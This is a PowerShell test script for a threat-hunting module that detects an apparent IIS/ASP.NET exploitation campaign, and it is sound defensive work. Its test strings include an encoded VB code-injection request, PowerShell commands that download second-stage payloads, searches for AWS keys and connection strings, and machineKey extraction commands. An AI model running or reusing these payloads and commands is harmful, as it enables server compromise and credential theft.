#requires -Version 5.1
$ErrorActionPreference = 'Stop'
Set-StrictMode -Version Latest
$root = Split-Path $PSScriptRoot -Parent
$onWindows = [Environment]::OSVersion.Platform -eq [PlatformID]::Win32NT
Import-Module (Join-Path $root 'NemesIIS.Hunting.psm1') -Force
$script:passed = 0
function Assert-True {
    param([bool]$Condition, [string]$Message)
    if (-not $Condition) { throw "FAIL: $Message" }
    $script:passed++
}
function Assert-Throws {
    param([scriptblock]$Action, [string]$Message)
    $threw = $false
    try { & $Action | Out-Null } catch { $threw = $true }
    Assert-True $threw $Message
}

$temporary = Join-Path ([System.IO.Path]::GetTempPath()) ('nemesiis-tests-' + [guid]::NewGuid().ToString('N'))
$null = New-Item -ItemType Directory -Path $temporary
try {
    foreach ($path in @('Invoke-NemesIISHunt.ps1', 'NemesIIS.Hunting.psm1', 'tests/Run-Tests.ps1')) {
        $tokens = $null; $errors = $null
        $null = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $root $path), [ref]$tokens, [ref]$errors)
        Assert-True (@($errors).Count -eq 0) "PowerShell parsing: $path ($errors)"
    }
    $iocs = @(Import-NemesIndicators (Join-Path $root 'indicators/iocs.csv'))
    # Windows PowerShell 5.1 emits a JSON array as one pipeline object; ForEach-Object unrolls it on all versions.
    $sources = @(Get-Content -Raw (Join-Path $root 'indicators/sources.json') | ConvertFrom-Json | ForEach-Object { $_ })
    Assert-True ($sources.Count -gt 1 -and $null -ne $sources[0].PSObject.Properties['id']) 'Source register parsed as individual entries'
    $sourceIds = @($sources | ForEach-Object { $_.id })
    Assert-True ($sourceIds.Count -eq @($sourceIds | Sort-Object -Unique).Count) 'Source IDs are unique'
    foreach ($ioc in $iocs) {
        Assert-True ($ioc.source_id -in $sourceIds) "Resolvable provenance for $($ioc.value)"
    }
    $invalid = Join-Path $temporary 'invalid.csv'
    @'
type,value,role,confidence,source_id,context
sha256,abc,payload,reported-malicious,test,Invalid length
'@ | Set-Content $invalid
    Assert-Throws { Import-NemesIndicators $invalid } 'Reject malformed hash rather than repairing it'
    @'
type,value,role,confidence,source_id,context
ipv4,999.1.2.3,c2,reported-malicious,test,Invalid address
'@ | Set-Content $invalid
    Assert-Throws { Import-NemesIndicators $invalid } 'Reject invalid IP address'
    @'
type,value,role,confidence,source_id,context
ipv4_cidr,143.244.55.0/33,scanner,correlation,test,Invalid prefix
'@ | Set-Content $invalid
    Assert-Throws { Import-NemesIndicators $invalid } 'Reject invalid IPv4 CIDR prefix'
    @'
type,value,role,confidence,source_id,context
ja4,invalid-fingerprint,tls-client-correlation,correlation,test,Invalid JA4
'@ | Set-Content $invalid
    Assert-Throws { Import-NemesIndicators $invalid } 'Reject malformed JA4 fingerprint'
    @'
type,value,role,confidence,source_id,context
filename_pattern,DeviceHealth_marker_?.txt,marker,correlation,test,Unsupported wildcard
'@ | Set-Content $invalid
    Assert-Throws { Import-NemesIndicators $invalid } 'Reject complex indicator patterns'
    Assert-True (@(Find-NemesTextIndicator 'x38.33.137.165 138.33.137.165 38.33.137.1650' $iocs).Count -eq 0) 'IP token boundaries'
    Assert-True (@(Find-NemesTextIndicator 'http://38.33.137.165:21053/' $iocs).value -contains '38.33.137.165') 'IP followed by port'
    Assert-True (Test-NemesIpv4InCidr '143.244.55.21' '143.244.55.0/24') 'IPv4 is inside reported CIDR'
    Assert-True (Test-NemesIpv4InCidr '143.244.55.255' '143.244.55.128/25') 'IPv4 honors CIDR boundary'
    Assert-True (-not (Test-NemesIpv4InCidr '143.244.54.255' '143.244.55.0/24')) 'IPv4 outside reported CIDR'
    Assert-True (-not (Test-NemesIpv4InCidr 'not-an-ip' '143.244.55.0/24')) 'Invalid IPv4 does not match CIDR'
    Assert-True (@(Find-NemesTextIndicator 'not888317.xyz 888317.xyz.evil' $iocs).Count -eq 0) 'Domain token boundaries'
    Assert-True (@(Find-NemesTextIndicator 'https://888317.xyz/path' $iocs).value -contains '888317.xyz') 'Domain in URL'
    $relay = 'nemesis-relay.infraestrutura-dab.workers.dev'
    Assert-True (@(Find-NemesTextIndicator "https://$relay/nc.ps1" $iocs | Where-Object type -eq 'domain').value -contains $relay) 'HarfangLab exact relay domain'
    Assert-True (@(Find-NemesTextIndicator "$relay.evil.example" $iocs | Where-Object value -eq $relay).Count -eq 0) 'Relay domain does not match a longer hostname'
    Assert-True (@(Find-NemesTextIndicator 'https://filebin.net/unrelated/test.ps1' $iocs).Count -eq 0) 'Do not flag shared hosting provider'
    Assert-True (@(Find-NemesTextIndicator 'http://38.33.137.165:30858/WmdrbOther' $iocs | Where-Object type -eq 'url').Count -eq 0) 'Full URL boundary prevents longer-path match'
    Assert-True (@(Find-NemesTextIndicator '"http://38.33.137.165:30858/Wmdrb"' $iocs | Where-Object type -eq 'url').Count -eq 1) 'Full URL inside quotes'
    Assert-True (@(Find-NemesTextIndicator 'https://filebin.net/nemesiis2026/test.ps1' $iocs | Where-Object type -eq 'url').Count -eq 1) 'Explicit staging prefix permits suffix'
    Assert-True (@(Find-NemesTextIndicator '"C:\ProgramData\winsvc.exe"' $iocs | Where-Object type -eq 'filepath').Count -eq 1) 'Reported path inside command quotes'
    Assert-True (@(Find-NemesTextIndicator 'C:\ProgramData\winsvc.exe.old' $iocs | Where-Object type -eq 'filepath').Count -eq 0) 'File path boundary'
    $encoded = '/%E2%80%9D,1)%E2%80%A8Shared%20Sub%20New/.../Windows/WinSxS/component/default.aspx'
    Assert-True (@(Test-NemesRequest $encoded) -contains 'IIS-REQUEST-INJECTION') 'Encoded request injection'
    Assert-True (@(Test-NemesRequest '/x%EF%BC%82,1)%E2%80%A8Shared%20Sub%20New/.../Windows/WinSxS/c/default.aspx') -contains 'IIS-REQUEST-INJECTION') 'Full-width quote and encoded line separator'
    Assert-True (@(Test-NemesRequest ($encoded -replace '%', '%25')) -contains 'IIS-REQUEST-INJECTION') 'Double-encoded request injection'
    Assert-True (@(Test-NemesRequest (ConvertFrom-NemesUrlEncoding $encoded)) -contains 'IIS-REQUEST-INJECTION') 'Decoded Unicode request injection'
    Assert-True (@(Test-NemesRequest '/Windows/WinSxS/component/default.aspx') -contains 'IIS-REQUEST-PIVOT') 'WinSxS target is only a pivot'
    Assert-True (@(Test-NemesRequest '/default.aspx?search=hello').Count -eq 0) 'Ordinary page is not suspicious'
    Assert-True (@(Test-NemesRequest '/images/.../test.png').Count -eq 0) 'Traversal alone is not enough'
    Assert-True (@(Test-NemesRequest '/ClientWebServic/') -contains 'IIS-CLIENTWEBSERVIC-PROBE') 'Field Effect misspelled ClientWebServic path'
    Assert-True (@(Test-NemesRequest '/folder/test.aspz') -contains 'IIS-ASPZ-EXTENSION-PROBE') 'Field Effect aspz pre-exploitation probe'
    Assert-True (@(Test-NemesRequest '/Windows/WinSxS/app/aspnet_webadmin/x%E2%80%A8y/default.aspx') -contains 'IIS-REQUEST-ASPWEBADMIN-UNICODE') 'WinSxS aspnet_webadmin Unicode marker request'
    Assert-True (-not (@(Test-NemesRequest '/Windows/WinSxS/app/aspnet_webadmin/default.aspx') -contains 'IIS-REQUEST-ASPWEBADMIN-UNICODE')) 'aspnet_webadmin correlation requires a Unicode marker'
    Assert-True (@(Test-NemesRequest '/(X(XA))/Windows/WinSxS/aspnet_webadmin/.../default.aspx') -contains 'IIS-REQUEST-NCSC-COOKILESS-TRAVERSAL') 'NCSC cookieless WinSxS/aspnet_webadmin traversal correlation'
    Assert-True (-not (@(Test-NemesRequest '/(X(XA))/Windows/WinSxS/aspnet_webadmin/default.aspx') -contains 'IIS-REQUEST-NCSC-COOKILESS-TRAVERSAL')) 'NCSC correlation requires abnormal traversal'
    $unicodeSpace = [string][char]0x200A
    Assert-True (@(Test-NemesRequest ("/Windows/WinSxS/aspnet_webadmin/x${unicodeSpace}y/default.aspx")) -contains 'IIS-REQUEST-ASPWEBADMIN-UNICODE') 'NCSC Unicode U+200A separator'
    $ls = [string][char]0x2028; $rq = [string][char]0x201D
    $evilRecord = '<?xml version="1.0" encoding="utf-8"?><preserve resultType="3" virtualPath="/(X(A))/:' + $rq + ',1)' + $ls +
        '#If P=0' + $ls + 'Shared Sub New' + $ls + 'HttpContext.Current.Response.Write(Environment.MachineName)/.../Windows/WinSxS/c/default.aspx" hash="1" assembly="App_Web_default.aspx.1d048950.bdd2djhb" />'
    $record = Test-NemesCompiledRecord $evilRecord
    Assert-True ($null -ne $record) 'Compiled record with VB directive breakout'
    Assert-True ($record.Assembly -eq 'App_Web_default.aspx.1d048950.bdd2djhb') 'Compiled record linked assembly'
    Assert-True ($record.Apis -contains 'HTTP response API' -and $record.Apis -contains 'Environment.MachineName') 'Compiled record API annotations'
    $escapedRecord = '<preserve virtualPath="/x&quot;,1)&#xA;Shared Sub New/default.aspx" assembly="App_Web_x" />'
    Assert-True ($null -ne (Test-NemesCompiledRecord $escapedRecord)) 'Compiled record with XML-escaped quote and newline'
    $benignRecord = '<?xml version="1.0" encoding="utf-8"?><preserve resultType="3" virtualPath="/shop/default.aspx" hash="1" assembly="App_Web_default.aspx.cdcab7d2.x1" />'
    Assert-True ($null -eq (Test-NemesCompiledRecord $benignRecord)) 'Benign compiled record'
    Assert-True ($null -eq (Test-NemesCompiledRecord '<preserve virtualPath="/a(1,2)/b.aspx" />')) 'Ordinary parentheses and comma are not a breakout'
    $noSeparator = '<preserve virtualPath="/x' + $rq + ',1)Shared Sub New/default.aspx" assembly="App_Web_x" />'
    Assert-True ($null -eq (Test-NemesCompiledRecord $noSeparator)) 'Quote and ,1) without a line separator is not a breakout'
    Assert-True (@(Test-NemesProcess 'cmd.exe' 'w3wp.exe' 'cmd /c (echo __NEM_1&whoami)') -contains 'PROCESS-CAMPAIGN-MARKER') 'MyCERT __NEM_ marker'
    Assert-True (@(Test-NemesProcess 'cmd.exe' 'w3wp.exe' 'cmd /c echo __NO_WEBCONFIG__') -contains 'PROCESS-CAMPAIGN-MARKER') 'Elastic __NO_WEBCONFIG__ marker'
    Assert-True (@(Test-NemesProcess 'cmd.exe' 'w3wp.exe' 'cmd /c (whoami) > %TEMP%\o & echo NemesIISEND-9c1f>>%TEMP%\o') -contains 'IIS-COMPLETION-MARKER') 'Talos NemesIISEND marker in IIS process chain'
    foreach ($completionMarker in @('NEMESIIS-END', 'NemesIISEND-9c1f', 'NEMESIIS-EOF-123', 'ENDNMSS', '__EXIT__')) {
        Assert-True (@(Test-NemesProcess 'cmd.exe' 'w3wp.exe' "cmd.exe /c echo $completionMarker") -contains 'IIS-COMPLETION-MARKER') "IIS process completion marker $completionMarker"
    }
    Assert-True (-not (@(Test-NemesProcess 'cmd.exe' 'explorer.exe' 'cmd.exe /c echo __EXIT__') -contains 'IIS-COMPLETION-MARKER')) 'Completion marker requires direct IIS worker parent'
    Assert-True (@(Test-NemesProcess 'powershell.exe' 'cmd.exe' "`$t.GetProperty('ValidationKeyInternal',`$f)") -contains 'PROCESS-KEY-DISCOVERY') 'machineKey extraction through reflection'
    Assert-True (@(Test-NemesProcess 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe' 'cmd.exe' 'MSBuild.exe /m:1 "C:\ProgramData\DeviceHealth_ab12\project.xml"') -contains 'RANSOMWARE-MSBUILD-DEVICEHEALTH') 'Huntress DeviceHealth MSBuild loader'
    Assert-True (@(Test-NemesRequest '/x%E2%80%9D,1)%E2%80%A8Reflection.Assembly.Load(b)/.../Windows/WinSxS/c/default.aspx') -contains 'IIS-REQUEST-INJECTION') 'Unit 42 reflective loader payload'
    Assert-True (@(Test-NemesRequest '/a/System.Reflection.Assembly.LoadFile(p)/.../.../b.aspx') -contains 'IIS-REQUEST-INJECTION') 'Reflective loader is VB-code evidence on its own with traversal'
    $load = Test-NemesImageLoad 'C:\Windows\System32\inetsrv\w3wp.exe' 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\1a\2b\App_Web_default.aspx.1d048950.bdd2djhb.dll'
    Assert-True ($load.Kind -eq 'AppWeb' -and $load.Assembly -eq 'App_Web_default.aspx.1d048950.bdd2djhb') 'Sysmon 7 App_Web load extracts assembly name'
    $mcbuilderLoad = Test-NemesImageLoad 'C:\Windows\Microsoft.NET\Framework\v4.0.30319\mcbuilder.exe' 'C:\ProgramData\mrmcoreR.dll'
    Assert-True ($mcbuilderLoad.Kind -eq 'ReportedDllLoad') 'Huntress mcbuilder.exe/mrmcoreR.dll load'
    $phoenixLoad = Test-NemesImageLoad 'C:\Windows\System32\inetsrv\w3wp.exe' 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\1a\2b\startup.dll'
    Assert-True ($phoenixLoad.Kind -eq 'AspNetCacheDll') 'PHOENIX ASP.NET cache DLL load by IIS worker'
    Assert-True ($null -eq (Test-NemesImageLoad 'C:\Windows\System32\notepad.exe' 'C:\ProgramData\mrmcoreR.dll')) 'Unrelated process DLL load is not classified'
    Assert-True ((Test-NemesImageLoad 'w3wp.exe' 'C:\Users\Public\Music\sspicli.dll').Kind -eq 'StagingDirectory') 'Sysmon 7 module from Public profile'
    Assert-True ((Test-NemesImageLoad 'w3wp.exe' 'C:\Windows\Temp\x.dll').Kind -eq 'StagingDirectory') 'Sysmon 7 module from Windows Temp'
    Assert-True ($null -eq (Test-NemesImageLoad 'w3wp.exe' 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MpOav.dll')) 'Defender module from ProgramData\Microsoft is not flagged'
    Assert-True ($null -eq (Test-NemesImageLoad 'w3wp.exe' 'C:\Windows\System32\kernel32.dll')) 'System module is not flagged'
    Assert-True ($null -eq (Test-NemesImageLoad 'explorer.exe' 'C:\Users\Public\x.dll')) 'Only IIS worker loads are considered'
    Assert-True (@(Find-NemesTextIndicator 'Hashes=SHA1=FFA12DB770EF4887CE6E2069B7556A895AF40C28,MD5=x' $iocs | Where-Object type -eq 'sha1').Count -eq 1) 'SHA-1 in Sysmon Hashes field'
    Assert-True (@(Find-NemesTextIndicator 'affa12db770ef4887ce6e2069b7556a895af40c28' $iocs | Where-Object type -eq 'sha1').Count -eq 0) 'SHA-1 token boundary'
    Assert-True (@(Find-NemesTextIndicator 'a 38.33.137.165 b 38.33.137.165 c' $iocs).Count -eq 1) 'Repeated indicator reported once'
    $both = @(Find-NemesTextIndicator 'GET http://38.33.137.165:30858/Wmdrb' $iocs)
    Assert-True ($both.type -contains 'url' -and $both.type -contains 'ipv4') 'IP inside a matched URL is still reported'
    $subset = @($iocs | Select-Object -First 3)
    Assert-True (@(Find-NemesTextIndicator '38.33.137.165' $subset).Count -eq 0) 'Matcher cache rebuilds for a different indicator set'
    Assert-True (@(Find-NemesTextIndicator '38.33.137.165' $iocs).Count -eq 1) 'Matcher cache rebuilds back to full set'
    $lines = foreach ($n in 1..2000) { "2026-12-09 01:00:00 192.0.2.$($n % 250) GET /page$n.aspx q=$n 200 Mozilla/5.0" }
    $watch = [System.Diagnostics.Stopwatch]::StartNew()
    foreach ($line in $lines) { $null = Find-NemesTextIndicator $line $iocs }
    $watch.Stop()
    Assert-True ($watch.Elapsed.TotalSeconds -lt 20) "Indicator matching of 2000 lines against $($iocs.Count) indicators took $([int]$watch.Elapsed.TotalMilliseconds) ms"
    $invalidSha1 = Join-Path $temporary 'invalid-sha1.csv'
    "type,value,role,confidence,source_id,context`nsha1,abc,payload,reported-malicious,test,x" | Set-Content $invalidSha1
    Assert-Throws { Import-NemesIndicators $invalidSha1 } 'Reject malformed SHA-1'
    Assert-True (@(Test-NemesRequest '/(X(A))/a/..?q=1') -contains 'IIS-REQUEST-COOKIELESS') 'Cookieless token with stale-query shape'
    Assert-True (@(Test-NemesRequest '/(X(A))/x%E2%80%A8y') -contains 'IIS-REQUEST-COOKIELESS') 'Cookieless token with encoded line separator'
    Assert-True (@(Test-NemesRequest '/(S(abc))/default.aspx').Count -eq 0) 'Ordinary cookieless session URL is not suspicious'
    $fullChain = @(Test-NemesRequest '/(X(A))/:%E2%80%9D,1)%E2%80%A8Shared+Sub+New/.../Windows/WinSxS/c/default.aspx')
    Assert-True ($fullChain.Count -eq 1 -and $fullChain[0] -eq 'IIS-REQUEST-INJECTION') 'Full chain reports injection only, not cookieless duplicate'
    Assert-True (@(Find-NemesTextIndicator 'GET /x 200 nemesiis-cve-2026-142748-poc' $iocs | Where-Object type -eq 'user_agent').Count -eq 1) 'PoC User-Agent'
    Assert-True (@(Find-NemesTextIndicator 'Mozilla/5.0+(compatible;+NEMESIIS-AUDITOR/1.0)' $iocs | Where-Object type -eq 'user_agent').Count -eq 1) 'User-Agent substring, case-insensitive'
    Assert-True (@(Find-NemesTextIndicator 'destination 198.211.104.54' $iocs | Where-Object type -eq 'ipv4').value -contains '198.211.104.54') 'Huntress ransomware beacon IP'
    Assert-True (@(Find-NemesTextIndicator 'GET http://198.211.104.54/data.js' $iocs | Where-Object type -eq 'url').value -contains 'http://198.211.104.54/data.js') 'Unit 42 Sorry payload URL'
    Assert-True (@(Find-NemesTextIndicator 'c172cb49d6d903249d222772f912abe5b8f0334d402eb0a7f8011ad4c949a7fe' $iocs | Where-Object type -eq 'sha256').Count -eq 1) 'Unit 42 ransom note SHA-256'
    Assert-True (@(Find-NemesTextIndicator 'SHA1=DC7354F29D4C16DD1311F0FE6CCA734D297C321B' $iocs | Where-Object type -eq 'sha1').Count -eq 1) 'ESET Autohunt SHA-1 is case insensitive'
    Assert-True (@(Find-NemesTextIndicator 'wss://179.43.175.22.nip.io/agent' $iocs | Where-Object type -eq 'url').Count -eq 1) 'Blackpoint FleetAgent WebSocket URL'
    Assert-True (@(Find-NemesTextIndicator 'mutex Global\WinSingle created' $iocs | Where-Object type -eq 'mutex').Count -eq 1) 'Huntress ransomware mutex'
    Assert-True (@(Find-NemesTextIndicator 'ba135902eab767b17147f7b6352febb81ea40b624b1e7d89d82a86cb29a89f25' $iocs | Where-Object type -eq 'sha256').Count -eq 1) 'SOCRadar First Seen SHA-256'
    Assert-True (@(Find-NemesTextIndicator 'https://ssl.aaaaaaaa.cyou/path' $iocs | Where-Object type -eq 'domain').value -contains 'ssl.aaaaaaaa.cyou') 'SOCRadar PDF domain'
    Assert-True (@($iocs | Where-Object { $_.type -eq 'task' -and $_.value -eq 'WinDefendUpdate' -and $_.source_id -eq 'previdian-mining-worm' -and $_.confidence -eq 'correlation' }).Count -eq 1) 'Previdian worm task retains correlation provenance'
    Assert-True (@($iocs | Where-Object { $_.type -eq 'mutex' -and $_.value -eq 'NemSrvV1' -and $_.confidence -eq 'correlation' }).Count -eq 1) 'Previdian unqualified mutex remains correlation only'
    Assert-True (@(Find-NemesTextIndicator 'outbound to 143.246.58.21' $iocs | Where-Object { $_.type -eq 'ipv4' -and $_.source_id -eq 'withsecure-labs' }).Count -eq 1) 'WithSecure payload-host IP'
    Assert-True (@(Find-NemesTextIndicator 'EDR detection: W3Wp Cmd Dump Web Config' $iocs | Where-Object source_id -eq 'withsecure-labs').Count -eq 1) 'WithSecure vendor detection vocabulary'
    $infrastructureMatches = @(Find-NemesTextIndicator 'recorde.nameresolve.online 196.251.102.210' $iocs)
    Assert-True ($infrastructureMatches.value -contains 'recorde.nameresolve.online') 'SOCRadar PDF domain indicator'
    Assert-True ($infrastructureMatches.value -contains '196.251.102.210') 'SOCRadar PDF IP indicator'
    Assert-True (@(Find-NemesTextIndicator '3942c2478e7505d4bf14cbd6d7950ae80eca21d4e074137fa564f769993391ec' $iocs | Where-Object type -eq 'sha256').Count -eq 1) 'SOCRadar PDF SHA-256'
    Assert-True (@(Test-NemesProcess 'C:\Windows\System32\cmd.exe' 'C:\Windows\System32\inetsrv\W3WP.EXE' '') -contains 'IIS-SUSPICIOUS-CHILD') 'Case-insensitive parent relationship without command-line logging'
    Assert-True (@(Test-NemesProcess 'whoami.exe' 'w3wp.exe' 'whoami') -contains 'IIS-SUSPICIOUS-CHILD') 'Direct discovery child without cmd'
    Assert-True (@(Test-NemesProcess 'vbc.exe' 'w3wp.exe' '') -contains 'IIS-DOTNET-COMPILER') 'VB compiler is a low-specificity lead'
    Assert-True (@(Test-NemesProcess 'csc.exe' 'w3wp.exe' '') -contains 'IIS-DOTNET-COMPILER') 'C# compiler is a low-specificity lead'
    Assert-True (@(Test-NemesProcess 'MSBuild.exe' 'w3wp.exe' 'MSBuild.exe') -contains 'IIS-MSBUILD-CHILD') 'IIS worker launching MSBuild'
    Assert-True (@(Test-NemesProcess 'powershell.exe' 'w3wp.exe' 'iwr http://160.119.71.127/bins/win.exe -OutFile %TEMP%\win.exe') -contains 'IIS-SECOND-STAGE-WIN-EXE') 'Field Effect IIS PowerShell second-stage download'
    Assert-True (-not (@(Test-NemesProcess 'powershell.exe' 'explorer.exe' 'iwr http://160.119.71.127/bins/win.exe -OutFile %TEMP%\win.exe') -contains 'IIS-SECOND-STAGE-WIN-EXE')) 'Second-stage download rule requires IIS worker parent'
    Assert-True (Test-NemesExfilStagingFile 'C:\Windows\Temp\nemesis_part_01.txt') 'HarfangLab numeric exfil-staging filename in TEMP'
    Assert-True (-not (Test-NemesExfilStagingFile 'C:\Windows\Temp\nemesis_part_x.txt')) 'Exfil-staging filename requires numeric suffix'
    Assert-True (-not (Test-NemesExfilStagingFile 'C:\inetpub\wwwroot\nemesis_part_01.txt')) 'Exfil-staging filename requires TEMP directory'
    Assert-True (@(Test-NemesProcess 'cmd.exe' 'w3wp.exe' 'cmd.exe /c echo artex-1234') -contains 'PROCESS-ARTEX-ECHO') 'ARTEX echo command under IIS ancestry'
    Assert-True (-not (@(Test-NemesProcess 'cmd.exe' 'explorer.exe' 'cmd.exe /c echo artex-1234') -contains 'PROCESS-ARTEX-ECHO')) 'ARTEX echo requires IIS ancestry'
    Assert-True (@(Test-NemesProcess 'powershell.exe' 'w3wp.exe' 'powershell.exe -c "iwr https://random.trycloudflare.com/stage.txt"') -contains 'IIS-POWERSHELL-CLOUDFLARE-TXT') 'IIS PowerShell Cloudflare TXT download'
    Assert-True (@(Test-NemesProcess 'powershell.exe' 'explorer.exe' 'iwr https://random.trycloudflare.com/stage.txt').Count -eq 0) 'Cloudflare TXT download outside IIS ancestry is not the direct-child rule'
    Assert-True (-not (@(Test-NemesProcess 'powershell.exe' 'w3wp.exe' 'iwr https://trycloudflare.com/stage.txt') -contains 'IIS-POWERSHELL-CLOUDFLARE-TXT')) 'Cloudflare base host does not match the reported tunnel subdomain shape'
    Assert-True (-not (@(Test-NemesProcess 'powershell.exe' 'w3wp.exe' 'powershell.exe Get-Date') -contains 'IIS-POWERSHELL-CLOUDFLARE-TXT')) 'Ordinary IIS PowerShell child does not get the Cloudflare TXT classification'
    Assert-True (@(Test-NemesProcess 'MSBuild.exe' 'cmd.exe' 'MSBuild.exe').Count -eq 0) 'Normal MSBuild without IIS parent is not the direct-child rule'
    Assert-True (@(Test-NemesProcess 'C:\Windows\System32\notepad.exe' 'C:\Windows\System32\inetsrv\w3wp.exe' '"C:\Windows\System32\notepad.exe"') -contains 'IIS-NOTEPAD-CHILD') 'IIS worker launching notepad without arguments'
    Assert-True (@(Test-NemesProcess 'notepad.exe' 'w3wp.exe' 'notepad.exe C:\temp\notes.txt').Count -eq 0) 'Notepad with a document argument is not the Sophos correlation'
    Assert-True (@(Test-NemesProcess 'cmd.exe' 'explorer.exe' 'cmd /c dir').Count -eq 0) 'Normal administrative cmd'
    Assert-True (@(Test-NemesProcess 'reg.exe' 'cmd.exe' 'reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s') -contains 'PROCESS-KEY-DISCOVERY') 'Key-discovery command independent of direct parent'
    Assert-True (@(Test-NemesProcess 'C:\Windows\System32\svchost.exe' 'services.exe' 'svchost.exe --bypass').Count -eq 0) 'Do not treat legitimate svchost path as temp payload'
    Assert-True (@(Test-NemesProcess 'findstr.exe' 'w3wp.exe' 'findstr /s /i /c:"AWS_ACCESS_KEY_ID" /c:"AWS_SECRET_ACCESS_KEY" C:\inetpub\wwwroot\*') -contains 'PROCESS-CLOUD-CREDENTIAL-DISCOVERY') 'Huntress AWS credential-variable search'
    Assert-True (@(Test-NemesProcess 'findstr.exe' 'explorer.exe' 'findstr AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY C:\temp\notes.txt').Count -eq 0) 'AWS search without IIS webroot is not the campaign rule'
    Assert-True (@(Test-NemesProcess 'findstr.exe' 'w3wp.exe' 'findstr /s /i connectionStrings C:\inetpub\wwwroot\*') -contains 'PROCESS-WEBROOT-SECRET-DISCOVERY') 'Huntress database-secret search under IIS ancestry'
    Assert-True (@(Test-NemesProcess 'findstr.exe' 'explorer.exe' 'findstr password C:\temp\notes.txt').Count -eq 0) 'Generic password search outside IIS is not the campaign rule'
    Assert-True (Test-NemesReportedWebRootWrite 'w3wp.exe' 'C:\inetpub\wwwroot\zz_probe.txt') 'IIS worker writes reported web-root probe file'
    Assert-True (Test-NemesReportedWebRootWrite 'w3wp.exe' 'C:\inetpub\wwwroot\site\win_upd.aspx') 'IIS worker writes reported web-root shell name'
    Assert-True (-not (Test-NemesReportedWebRootWrite 'powershell.exe' 'C:\inetpub\wwwroot\win_upd.aspx')) 'Web-root write requires IIS worker context'
    Assert-True (@(Test-NemesProcess 'C:\ProgramData\ASPNET_Cache\iisexpress_worker.exe' 'services.exe' '') -contains 'PHOENIX-XMRIG-PROCESS') 'PHOENIX worker process path'
    Assert-True (Test-NemesTaskEvent 4698 '\UpdateIntegrity' '<Command>datacheck.js</Command>') 'Huntress UpdateIntegrity task creation'
    Assert-True (Test-NemesTaskEvent 4702 '\UpdateIntegrity' '<Command>datacheck.js</Command>') 'Huntress UpdateIntegrity task update'
    Assert-True (-not (Test-NemesTaskEvent 4698 '\UpdateIntegrity' '<Command>other.js</Command>')) 'UpdateIntegrity task needs datacheck.js'
    Assert-True (-not (Test-NemesTaskEvent 4702 '\OtherTask' '<Command>datacheck.js</Command>')) 'datacheck.js needs UpdateIntegrity task'
    Assert-True (Test-NemesReportedWormTask 4698 '\WinDefendUpdate' '<Command>C:\Windows\Temp\heal.bat</Command>') 'Previdian worm task and reported action'
    Assert-True (Test-NemesReportedWormTask 4702 '\Microsoft\MyTaska' '<Command>C:\Windows\Temp\conhoz.exe</Command>') 'WithSecure MyTaska task and reported action'
    Assert-True (-not (Test-NemesReportedWormTask 4698 '\WinDefendUpdate' '<Command>C:\Windows\Temp\other.bat</Command>')) 'Worm task requires matching action'
    Assert-True (-not (Test-NemesReportedWormTask 4698 '\MyTaskaExtra' '<Command>C:\Windows\Temp\conhoz.exe</Command>')) 'Similar task name is not the reported task'
    Assert-True (-not (Test-NemesReportedWormTask 4698 '\MyTaska' '<Command>C:\Windows\Temp\conhoz.exe.old</Command>')) 'Similar action filename is not the reported payload'
    Assert-True (-not (Test-NemesReportedWormTask 4699 '\MyTaska' '<Command>C:\Windows\Temp\conhoz.exe</Command>')) 'Deletion events do not satisfy task creation/update correlation'
    Assert-True (Test-NemesAccountEvent 4720 'nmsadm' '') 'Reported local account creation'
    Assert-True (Test-NemesAccountEvent 4732 '' 'CN=nmsadm,CN=Users,DC=example,DC=com') 'Reported account added to local group'
    Assert-True (-not (Test-NemesAccountEvent 4720 'nmsadm2' '')) 'Similar account name is not the reported account'
    Assert-True (Test-NemesAutohuntTaskName '\Microsoft\Windows\WinDefUpd') 'Autohunt WinDefUpd task'
    Assert-True (Test-NemesAutohuntTaskName 'WinDefUpdBoot') 'Autohunt WinDefUpdBoot task'
    Assert-True (-not (Test-NemesAutohuntTaskName 'WinDefUpdate')) 'Similar task name is not the reported task'
    $deviceTask = '<Task><Triggers><RegistrationTrigger /></Triggers><Actions><Exec><Command>MSBuild.exe</Command><Arguments>C:\ProgramData\DeviceHealth_ab12\project.xml</Arguments></Exec></Actions></Task>'
    Assert-True (Test-NemesDeviceHealthTask 4698 '\Microsoft\Windows\DeviceHealth\Loader' $deviceTask) 'DeviceHealth registration trigger and MSBuild task'
    Assert-True (-not (Test-NemesDeviceHealthTask 4698 '\Microsoft\Windows\DeviceHealth\Loader' '<Task><Command>other.exe</Command></Task>')) 'DeviceHealth task path alone is not the 4698 ransomware rule'
    Assert-True (Test-NemesDeviceHealthTask 4699 '\Microsoft\Windows\DeviceHealth\Loader' '') 'DeviceHealth task deletion remains a historical pivot'
    foreach ($name in @('WinComponent', '\WinUpdate', '\Microsoft\Windows\WinWatchdog')) {
        Assert-True (Test-NemesReportedTaskName $name) "Reported ARTEX task $name"
    }
    Assert-True (-not (Test-NemesReportedTaskName 'WindowsUpdate')) 'Similar ARTEX task name is not matched'
    Assert-True (Test-NemesEdgeUpdateTask '\MicrosoftEdgeUpdateTaskAB12' '<Command>C:\Temp\run.cmd</Command>') 'Reported Edge task and run.cmd action'
    Assert-True (-not (Test-NemesEdgeUpdateTask '\MicrosoftEdgeUpdateTaskAB12' '<Command>setup.exe</Command>')) 'Edge task requires run.cmd action'
    Assert-True (-not (Test-NemesEdgeUpdateTask '\MicrosoftEdgeUpdateTaskABCDE' '<Command>run.cmd</Command>')) 'Edge task suffix requires exactly four hex characters'
    Assert-True (Test-NemesTemporaryArtifact 'C:\Windows\System32\inetsrv\w3wp.exe' 'C:\Windows\Temp\nms') 'AhnLab TEMP nms artifact under IIS ancestry'
    Assert-True (Test-NemesTemporaryArtifact 'w3wp.exe' 'C:\Users\pool\AppData\Local\Temp\nn.txt') 'AhnLab TEMP nn.txt artifact under IIS ancestry'
    Assert-True (Test-NemesTemporaryArtifact 'w3wp.exe' 'C:\Windows\Temp\o') 'COGNNA TEMP o artifact'
    Assert-True (-not (Test-NemesTemporaryArtifact 'notepad.exe' 'C:\Windows\Temp\o')) 'TEMP artifact helper requires IIS worker ancestry'
